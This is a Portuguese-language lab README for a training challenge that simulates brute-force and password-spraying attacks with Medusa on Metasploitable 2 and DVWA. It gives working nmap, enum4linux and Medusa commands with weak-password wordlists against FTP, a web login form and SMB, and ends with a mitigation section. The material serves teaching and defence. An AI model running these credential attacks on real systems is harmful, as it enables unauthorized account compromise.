# Simulação de Ataques de Força Bruta com Medusa e Kali Linux

Projeto prático desenvolvido para o desafio da **DIO (Digital Innovation One)** com o objetivo de simular cenários de ataques de força bruta e *password spraying* em ambiente controlado, utilizando **Kali Linux**, **Metasploitable 2**, **DVWA** e a ferramenta **Medusa**, além de propor medidas de prevenção e mitigação.

> **Aviso Ético:** Todos os testes e comandos documentados neste repositório foram executados exclusivamente em ambiente de laboratório isolado (máquinas virtuais locais) para fins educacionais e de auditoria de segurança defensiva. Nunca utilize essas técnicas em sistemas sem autorização prévia.

---

## Sumário

1. [Arquitetura do Ambiente](#arquitetura-do-ambiente)
2. [Reconhecimento Inicial](#reconhecimento-inicial)
3. [Cenário 1: Força Bruta em FTP](#cenário-1-força-bruta-em-ftp)
4. [Cenário 2: Força Bruta em Formulário Web (DVWA)](#cenário-2-força-bruta-em-formulário-web-dvwa)
5. [Cenário 3: Enumeração SMB e Password Spraying](#cenário-3-enumeração-smb-e-password-spraying)
6. [Wordlists Utilizadas](#wordlists-utilizadas)
7. [Limitações do Medusa e Ferramentas Complementares](#limitações-do-medusa-e-ferramentas-complementares)
8. [Medidas de Prevenção e Mitigação](#medidas-de-prevenção-e-mitigação)
9. [Referências](#referências)

---

## Arquitetura do Ambiente

O laboratório foi estruturado no **VirtualBox** utilizando duas máquinas virtuais conectadas em rede interna (**Host-Only**), garantindo isolamento total da rede externa:

| Máquina | Função | Sistema / Aplicação |
| :--- | :--- | :--- |
| **Atacante** | Execução dos testes e enumeração | Kali Linux (com `medusa`, `nmap`, `enum4linux`, `smbclient`) |
| **Alvo** | Ambiente intencionalmente vulnerável | Metasploitable 2 (FTP, SMB, DVWA) |

- **Download Kali Linux:** [kali.org/get-kali](https://www.kali.org/get-kali/#kali-platforms)
- **Download Metasploitable 2:** [SourceForge - Metasploitable](https://sourceforge.net/projects/metasploitable/files/)

---

## Reconhecimento Inicial

Antes de iniciar os ataques simulados, validamos a conectividade com o alvo e identificamos os serviços e portas expostos:

```bash
# Testar conectividade com a máquina alvo
ping -c 3 <IP_DO_ALVO>

# Escanear portas e versões de serviços comuns (FTP, SSH, HTTP, SMB)
nmap -sV -p 21,22,80,445,139 <IP_DO_ALVO>
```

---

## Cenário 1: Força Bruta em FTP

Serviços FTP com credenciais padrão ou versões desatualizadas representam um risco crítico em redes internas.

### 1. Criação das Wordlists

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

### 2. Execução do Ataque com Medusa

```bash
medusa -h <IP_DO_ALVO> -U users.txt -P pass.txt -M ftp -t 6
```

- `-h`: IP do alvo.
- `-U`: Lista de usuários (`users.txt`).
- `-P`: Lista de senhas (`pass.txt`).
- `-M ftp`: Módulo FTP do Medusa.
- `-t 6`: Número de threads simultâneas.

### 3. Validação do Acesso

Após o Medusa identificar uma combinação válida (ex.: `msfadmin:msfadmin`), validamos o acesso diretamente via cliente FTP:

```bash
ftp <IP_DO_ALVO>
```

---

## Cenário 2: Força Bruta em Formulário Web (DVWA)

Neste cenário, simulamos a automação de tentativas de login em um formulário web utilizando o **DVWA (Damn Vulnerable Web Application)** hospedado no Metasploitable 2.

### 1. Inspeção do Formulário

1. Acessar no navegador: `http://<IP_DO_ALVO>/dvwa/login.php`
2. Abrir o **DevTools** (`F12`) → aba **Network** para inspecionar os parâmetros enviados na requisição `POST` (`username`, `password`, `Login`) e a mensagem de erro retornada (`Login failed`).

### 2. Execução do Ataque com Medusa

```bash
medusa -h <IP_DO_ALVO> -U users.txt -P pass.txt -M http \
  -m Page:'/dvwa/login.php' \
  -m Form:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'Fail=Login failed' -t 6
```

- `-M http`: Módulo HTTP do Medusa.
- `-m Page`: Caminho da página de login.
- `-m Form`: Estrutura dos campos do formulário (`^USER^` e `^PASS^` são substituídos dinamicamente).
- `-m Fail`: Texto presente na resposta quando o login falha.

---

## Cenário 3: Enumeração SMB e Password Spraying

O protocolo **SMB (Server Message Block)** é amplamente utilizado para compartilhamento de arquivos e impressoras em redes corporativas. Quando mal configurado, permite a enumeração de usuários e ataques de **Password Spraying** (testar poucas senhas comuns contra vários usuários para evitar bloqueio de conta).

### 1. Enumeração de Usuários com `enum4linux`

```bash
enum4linux -a <IP_DO_ALVO> | tee enum4_output.txt
less enum4_output.txt
```

### 2. Criação das Wordlists para Spraying

```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

### 3. Execução do Password Spraying com Medusa

```bash
medusa -h <IP_DO_ALVO> -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

- `-M smbnt`: Módulo específico para autenticação SMB.
- `-t 2`: 2 threads simultâneas por host.
- `-T 50`: Até 50 hosts em paralelo (útil em cenários corporativos maiores).

### 4. Validação do Acesso com `smbclient`

```bash
smbclient -L //<IP_DO_ALVO> -U msfadmin
```

---

## Wordlists Utilizadas

As wordlists criadas durante o laboratório estão disponíveis na pasta [`wordlists/`](./wordlists):

- [`wordlists/users.txt`](./wordlists/users.txt) — Lista básica de usuários comuns.
- [`wordlists/pass.txt`](./wordlists/pass.txt) — Lista básica de senhas fracas.
- [`wordlists/smb_users.txt`](./wordlists/smb_users.txt) — Usuários identificados para testes SMB.
- [`wordlists/senhas_spray.txt`](./wordlists/senhas_spray.txt) — Senhas comuns para *password spraying*.

---

## Limitações do Medusa e Ferramentas Complementares

O **Medusa** é um excelente ponto de partida para auditorias baseadas em tentativa e erro, porém possui limitações em cenários modernos com proteção contra automação (como CAPTCHAs, tokens CSRF dinâmicos e *rate limiting* agressivo).

Outras ferramentas estudadas durante a trilha no Kali Linux:
- **Hydra** e **Ncrack**: Alternativas rápidas para força bruta em diversos protocolos de rede.
- **Patator**: Ferramenta modular em Python com alto grau de customização.
- **John the Ripper**: Quebra de hashes offline.
- **WPScan**: Auditoria específica para ambientes WordPress.

---

## Medidas de Prevenção e Mitigação

Os testes demonstram que firewalls isolados não impedem comprometimentos se as credenciais forem fracas. Recomendações essenciais:

1. **Política de Senhas Fortes:** Exigir senhas longas, complexas e únicas, evitando senhas padrão de fábrica.
2. **Bloqueio de IP e Rate Limiting:** Implementar ferramentas como *Fail2Ban* ou regras de WAF para bloquear IPs após múltiplas tentativas falhas.
3. **Autenticação Multifator (MFA):** Adicionar uma segunda camada de verificação para impedir acessos mesmo em caso de vazamento de senha.
4. **Segmentação de Rede:** Restringir o acesso a serviços administrativos (FTP, SMB, SSH) apenas a sub-redes ou VPNs autorizadas.
5. **Atualização e Hardening:** Manter serviços atualizados e desativar protocolos legados ou desnecessários.
6. **Auditoria Contínua:** Utilizar ferramentas como o próprio Medusa de forma preventiva para identificar contas vulneráveis antes de um atacante.

---

## Referências

- [Kali Linux — Documentação Oficial](https://www.kali.org/docs/)
- [Medusa — Documentação](https://github.com/jmk-foofus/medusa)
- [Nmap — Manual Oficial](https://nmap.org/book/man.html)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
